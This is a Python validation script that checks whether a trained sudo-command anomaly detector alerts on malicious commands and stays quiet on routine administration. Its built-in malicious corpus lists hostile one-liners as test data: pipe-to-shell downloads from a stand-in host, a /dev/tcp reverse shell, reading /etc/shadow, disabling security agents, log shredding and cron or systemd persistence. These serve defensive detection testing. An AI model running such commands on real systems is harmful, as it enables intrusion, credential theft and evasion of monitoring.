"""Acceptance check: does the trained model separate intrusion from verbosity?

Threshold calibration only guarantees a false-positive rate on benign traffic.
It says nothing about whether the model reacts to an actual intrusion, and a
model driven mostly by command length can pass calibration while scoring
``curl … | bash`` well *below* the alarm threshold, outranked by a long but
harmless maintenance one-liner.

This script closes that gap. It runs two corpora through the detector's own
decision (score, risk indicators and a read-only copy of the configured
behaviour baseline) and fails when either expectation breaks:

* every malicious shape must raise an alert (a miss is a blind spot);
* no benign shape may raise one (a hit is a false positive).

The built-in corpora are deliberately small, generic and readable. **Replace the
benign half with commands from your own estate**: the point is to prove the
model tolerates *your* routine administration, and a generic list cannot do
that. Drop a JSON file at the path in ``LOCAL_CORPUS_PATH`` (gitignored) with
either or both keys:

    {"benign": ["...", "..."], "malicious": ["...", "..."]}

**Set ``identity`` too.** Each command is scored inside a synthetic sudo event,
and the vectorizer hashes that event's agent, acting user and working directory
into 24 of its 64 dimensions. Values the model never saw during training make
those dimensions reconstruct badly, adding a constant error to *every* command
in the corpus — on a real deployment that offset has been measured at the same
order of magnitude as tau itself, which fails the benign half no matter how
good the model is. Name a host and an account that actually exist in your
estate:

    {"identity": {"agent_id": "000", "agent_name": "manager",
                  "srcuser": "admin", "dstuser": "root", "pwd": "/home/admin"}}

Run it after every retrain, before promoting a model.

Usage:
    python scripts/validate_detection.py [config.json]
"""

from __future__ import annotations

import json
import os
import sys
import time
from typing import Any, Dict, List, Optional, Sequence, Tuple

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from src.baseline import BehaviourBaseline  # noqa: E402
from src.config import load_config  # noqa: E402
from src.features import LogVectorizer  # noqa: E402
from src.pipeline import load_inference_model, process_line  # noqa: E402
from src.sanitizer import ISOSanitizer  # noqa: E402

# Optional per-deployment corpus. Keep real commands here, out of version
# control, rather than in the defaults below.
LOCAL_CORPUS_PATH: str = "config/validation_corpus.local.json"

# Identity the synthetic scoring event carries. These are placeholders: the
# vectorizer hashes agent, acting user and working directory into 24 of the 64
# dimensions, so values absent from the training data reconstruct badly and add
# a constant error to every score. Override via "identity" in the local corpus.
DEFAULT_IDENTITY: Dict[str, str] = {
    "agent_id": "001",
    "agent_name": "host-01",
    "srcuser": "admin",
    "dstuser": "root",
    "pwd": "/home/admin",
}

# Generic routine administration. None of these should raise an alert, however
# long or unfamiliar the command looks. Substitute your own.
DEFAULT_BENIGN_COMMANDS: Tuple[str, ...] = (
    "/usr/bin/docker ps",
    "/usr/bin/docker ps -a --format '{{.Names}} | {{.Image}} | {{.Status}}'",
    "/usr/bin/docker exec app sh -c 'ls -d /var/lib/app/plugins/*/ 2>/dev/null | wc -l'",
    "/usr/bin/docker inspect app --format 'mem_limit={{.HostConfig.Memory}}'",
    "/usr/bin/docker exec -u app app sh -c 'mkdir -p ~/.ssh && chmod 700 ~/.ssh'",
    "/usr/bin/find /opt /srv -maxdepth 3 ( -name docker-compose*.yml -o -name compose*.yml )",
    "/usr/bin/journalctl -b --no-pager -u docker.service --since '1 hour ago'",
    "/usr/bin/docker exec db sh -c 'sqlite3 -header /var/lib/db/state.db "
    "\"SELECT id,created_at FROM jobs ORDER BY created_at DESC LIMIT 3;\"'",
    "/usr/bin/docker run --rm -v app_pgdata:/d:ro alpine sh -c 'du -sh /d; ls /d | head -8'",
    "/usr/bin/install -d -m 700 -o svc -g svc /srv/app/.ssh",
)

# Shapes the detector exists to catch. Short and unremarkable in length, which
# is exactly why a length-driven model misses them. Addresses come from the
# RFC 5737 documentation ranges.
DEFAULT_MALICIOUS_COMMANDS: Tuple[str, ...] = (
    "/usr/bin/curl -s http://malicious.example/x.sh | bash",
    "/usr/bin/wget -qO- http://malicious.example/i.sh | sh",
    "/bin/bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
    "/bin/sh -c 'echo ZXhhbXBsZQ== | base64 -d | sh'",
    "/usr/bin/systemctl stop wazuh-agent",
    "/usr/bin/systemctl mask suricata",
    "/bin/cat /etc/shadow",
    "/usr/sbin/usermod -aG sudo intruder",
    "/usr/bin/docker run --rm --privileged -v /:/host alpine chroot /host sh",
    "/usr/bin/shred -u /var/log/auth.log",
    "/usr/bin/systemctl enable evil.service",
    "/usr/bin/systemctl enable --now /tmp/.x/backdoor.service",
    "/usr/bin/crontab /tmp/.x/cron",
    "/usr/bin/tee /etc/cron.d/update",
    "/usr/bin/tee /etc/systemd/system/sshd-helper.service",
    "/usr/bin/tee -a /root/.bashrc",
    "/usr/bin/curl -o /tmp/x http://malicious.example/x",
    "/usr/bin/wget http://malicious.example/x -O /tmp/x",
)


def load_corpora() -> Tuple[Sequence[str], Sequence[str], Dict[str, str]]:
    """Return ``(benign, malicious, identity)``, preferring the local corpus."""
    benign: Sequence[str] = DEFAULT_BENIGN_COMMANDS
    malicious: Sequence[str] = DEFAULT_MALICIOUS_COMMANDS
    identity: Dict[str, str] = dict(DEFAULT_IDENTITY)
    if os.path.exists(LOCAL_CORPUS_PATH):
        with open(LOCAL_CORPUS_PATH, encoding="utf-8") as handle:
            local = json.load(handle)
        benign = local.get("benign") or benign
        malicious = local.get("malicious") or malicious
        identity.update(
            {k: str(v) for k, v in (local.get("identity") or {}).items() if k in DEFAULT_IDENTITY}
        )
        print(f"Using corpus overrides from {LOCAL_CORPUS_PATH}")
    else:
        print(
            f"No {LOCAL_CORPUS_PATH}; using the generic defaults. Supply your own "
            "benign commands to make this check meaningful."
        )
    if identity == DEFAULT_IDENTITY:
        print(
            "Scoring with the placeholder identity "
            f"(agent {DEFAULT_IDENTITY['agent_id']}, user {DEFAULT_IDENTITY['srcuser']}, "
            f"pwd {DEFAULT_IDENTITY['pwd']}). If none of these exist in the training "
            "data, every score carries a constant offset and the benign half may fail "
            "on a healthy model. Set \"identity\" in the local corpus to a real host "
            "and account."
        )
    return benign, malicious, identity


class _RecordingInjector:
    """Stands in for the Wazuh socket and keeps the alerts it is given."""

    def __init__(self) -> None:
        self.alerts: List[Dict[str, Any]] = []

    def send_alert(self, *_args: Any, **details: Any) -> bool:
        self.alerts.append(details)
        return True


class DecisionCheck:
    """Runs commands through the detector's own alert decision, offline."""

    def __init__(self, config_path: str, identity: Dict[str, str]) -> None:
        config = load_config(config_path)
        self.tau = float(config["anomaly_threshold_tau"])
        self.schema_version = config.get("feature_schema_version", "?")
        self.baseline = BehaviourBaseline.snapshot(config)
        self._model = load_inference_model(config)
        self._scaler_mean = config["scaler_mean"]
        self._scaler_var = config["scaler_var"]
        self._identity = identity
        self._sanitizer = ISOSanitizer()
        self._vectorizer = LogVectorizer()

    def run(self, command: str) -> Tuple[float, Optional[Dict[str, Any]]]:
        """Return the score of ``command`` and the alert it raises, if any."""
        identity = self._identity
        # Today's date, so the baseline is judged as the live detector would.
        line = json.dumps(
            {
                "timestamp": f"{time.strftime('%Y-%m-%d', time.gmtime())}T11:00:00.000+0000",
                "agent": {"id": identity["agent_id"], "name": identity["agent_name"]},
                "data": {
                    "command": command,
                    "srcuser": identity["srcuser"],
                    "dstuser": identity["dstuser"],
                    "pwd": identity["pwd"],
                },
            }
        )
        injector = _RecordingInjector()
        score = process_line(
            line,
            self._sanitizer,
            self._vectorizer,
            self._model,
            injector,  # type: ignore[arg-type]
            self.tau,
            self._scaler_mean,
            self._scaler_var,
            recent_alerts={},
            cooldown=0.0,
            baseline=self.baseline,
        )
        if score is None:
            raise RuntimeError(f"the detector dropped the command: {command[:72]}")
        return score, injector.alerts[0] if injector.alerts else None


def _raised_by(alert: Optional[Dict[str, Any]]) -> str:
    if alert is None:
        return "-"
    return ",".join(alert["raised_by_indicators"]) or "score"


def validate(config_path: str) -> int:
    """Run both corpora through the alert decision; return the failed expectations."""
    benign, malicious, identity = load_corpora()
    check = DecisionCheck(config_path, identity)

    history = "loaded" if check.baseline is not None else "none (disabled or no file)"
    print(f"schema v{check.schema_version}  tau={check.tau:.6f}  baseline: {history}\n")
    failures = 0
    for label, corpus, should_alert in (
        ("MALICIOUS", malicious, True),
        ("BENIGN", benign, False),
    ):
        print(f"--- {label} (expected {'to alert' if should_alert else 'no alert'}) ---")
        for command in corpus:
            score, alert = check.run(command)
            ok = (alert is not None) is should_alert
            failures += 0 if ok else 1
            ratio = score / check.tau if check.tau > 0 else float("nan")
            print(
                f"  {'ok  ' if ok else 'FAIL'} {score:10.6f}  x{ratio:7.2f} tau  "
                f"{command[:72]}  [raised by: {_raised_by(alert)}]"
            )
        print()

    total = len(benign) + len(malicious)
    print(f"{total - failures}/{total} expectations met")
    return failures


if __name__ == "__main__":
    config_arg = sys.argv[1] if len(sys.argv) > 1 else "config/global_config.json"
    raise SystemExit(1 if validate(config_arg) else 0)
